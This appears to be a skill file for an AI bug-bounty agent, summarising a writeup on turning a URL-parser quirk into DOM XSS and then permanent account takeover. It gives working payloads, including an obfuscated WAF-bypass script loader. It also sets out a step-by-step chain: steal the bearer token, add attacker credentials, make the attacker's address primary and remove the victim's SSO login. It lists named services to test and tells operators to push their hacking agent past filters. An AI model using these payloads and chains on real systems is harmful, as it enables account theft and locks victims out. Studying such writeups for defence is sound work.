---
name: url-parser-xss-ato
description: One-link account takeover via URL parser quirk — non-special scheme opaque path bypasses a pathname sanitizer into DOM XSS, then a no-password addLogin route turns a stolen bearer token into permanent ATO. From Mushroom.Cat writeup (bug bounty, CVSS 9.6 Critical).
---

# URL Parser Quirk → DOM XSS → Account Takeover

Source: https://mushroom.cat/bugbounty/one-link-account-takeover-url-parser-xss
(Mushroom.Cat — real bounty, CVSS 9.6 Critical, mostly done by the author's hackbot
with human nudges.)

## 1. The parser quirk (core bug)

A redirect sanitizer that looks safe:

```js
const toRelativeUrl = value => {
    const parsed = new URL(value, "https://target.com")
    return parsed.pathname.startsWith("//")
        ? undefined
        : parsed.pathname + parsed.search
}
// result -> window.location.href = redirectTarget
```

It assumes `.pathname` always returns a normal path starting with `/`. It does not.

- `http:`/`https:` are **special schemes** — the parser separates host and path.
- Unknown schemes like `lol:` are **non-special** — the text after the scheme is stored
  as one **opaque path**:

```js
new URL("lol:javascript:alert(1)", "https://target.com").pathname
// "javascript:alert(1)"
```

The sanitizer strips the outer `lol:` scheme and returns `javascript:alert(1)` — a
complete second URL. `pathname` does not start with `//`, so it passes, then
`location.href = "javascript:alert(1)"` executes on the target origin. **The
sanitizer removes one scheme and accidentally reveals another.**

**Test anywhere a redirect/next_url is sanitized with `new URL()` + pathname:**
- `?next_url=lol:javascript:alert(1)` (or `data:`, `vbscript:` variants)
- First proof without tripping filters: `?next_url=lol:javascript:name` with the
  markup parked in `window.name` by the attacker page — nothing interesting
  travels through the parameter itself.

## 2. WAF bypass (when the parameter is filtered)

Blocked in the writeup: `alert`, `confirm`, `prompt`, `fetch`, `document.write`,
`String.fromCharCode`, parentheses, square brackets, backticks, `onerror=`, `<`,
`data:`. Encoding did not help (WAF decoded first). What worked:

- String concatenation to build blocked words at runtime (`'dat' + 'a:'` = `data:`)
- Hex escapes (`\x3c` instead of literal `<`)
- A remote `script src` assembled at runtime

Final self-contained loader:

```
lol:javascript:a='\x3c';b='dat';a+'script src='+b+'a:text/javascript;base64,<BASE64_PAYLOAD>\x3e'+a+'/script\x3e'
```

It evaluates to `<script src="data:text/javascript;base64,..."></script>` — the browser
replaces the page with that HTML and loads the real JS from the `data:` URL.

## 3. From XSS to permanent ATO (impact maximization)

1. XSS runs same-origin → read the app's own bootstrap endpoint
   (`GET /api/me/bootstrap`) → steal the `api_token` (ES256 bearer JWT). The token
   works outside the victim's browser.
2. The obvious routes are gated: change email wants the current password,
   change password wants the old password. **Do not stop there — read the whole
   account-settings module, not just what the UI shows.** An old source map had
   it unminified, with three operations side by side:
   - `changeEmail` — needs current password
   - `changePassword` — needs old password
   - `addLogin: POST /api/v4/me/accounts {email, password}` — needs **neither**.
     It exists for SSO signups (Google/Facebook/Apple) that never picked a
     password, so there is no old password it could ask for. The caller picks
     both email and password; the only guard is the bearer token.
3. With the stolen token: `POST /api/v4/me/accounts` with attacker email +
   attacker-chosen password → 201 Created. Attacker logs in directly.
4. Persistence: the new attacker address silently becomes `primary` — which is
   also the password-recovery address. Then use the new password to pass the
   password check and change the email again, and `DELETE
   /api/social_accounts?type=google` to remove the victim's Google login. The
   victim's "Sign in with Google" now creates a new empty account; the original
   account stays under the attacker. No self-service recovery path.

Chain: crafted login link → DOM XSS → read bearer → add attacker credentials →
attacker logs in → attacker address becomes primary → remove victim SSO login →
permanent ATO. CVSS 9.6 Critical.

## 4. Where to apply this (our queue)

- **Bullpen H-2 / H-8 (wallet linking, SSO linking, email change, account
  recovery):** same pattern — map the whole account/link module via JS bundles
  and source maps; look for a route that adds a credential/login without
  re-auth (the `addLogin` shape). Test what the backend enforces, not what the
  UI shows (role-split-pipeline: severity only from execution).
- **Any `next_url`/redirect param** in Bullpen, Hookdeck, Fastmail, BetterTeam
  web surfaces: test the `lol:javascript:` opaque-path bypass against the
  sanitizer, plus `//` handling. A param/header alone proves nothing —
  execute it (no-exploit-no-report).
- **Source maps are gold:** an old/unminified source map can expose the whole
  settings module including routes the UI never shows.

## 5. Author's meta-lessons (worth keeping)

- The hunt was mostly done by the author's hackbot with nudges — but the agent
  **stopped at the WAF** even though bypassing was in its instructions. Always
  watch what your agent is doing; a blocked step is not a dead end.
- A candidate the agent had killed turned out to be totally valid and got
  rewarded. Do not let the agent (or a first-pass verdict) kill a hypothesis
  without execution evidence.
- **Impact is a multiplier:** map every single functionality and work on
  improving the CVSS vectors. This finding was rated High at first (Availability
  None); finding an availability vector made it Critical — roughly 2x the bounty.
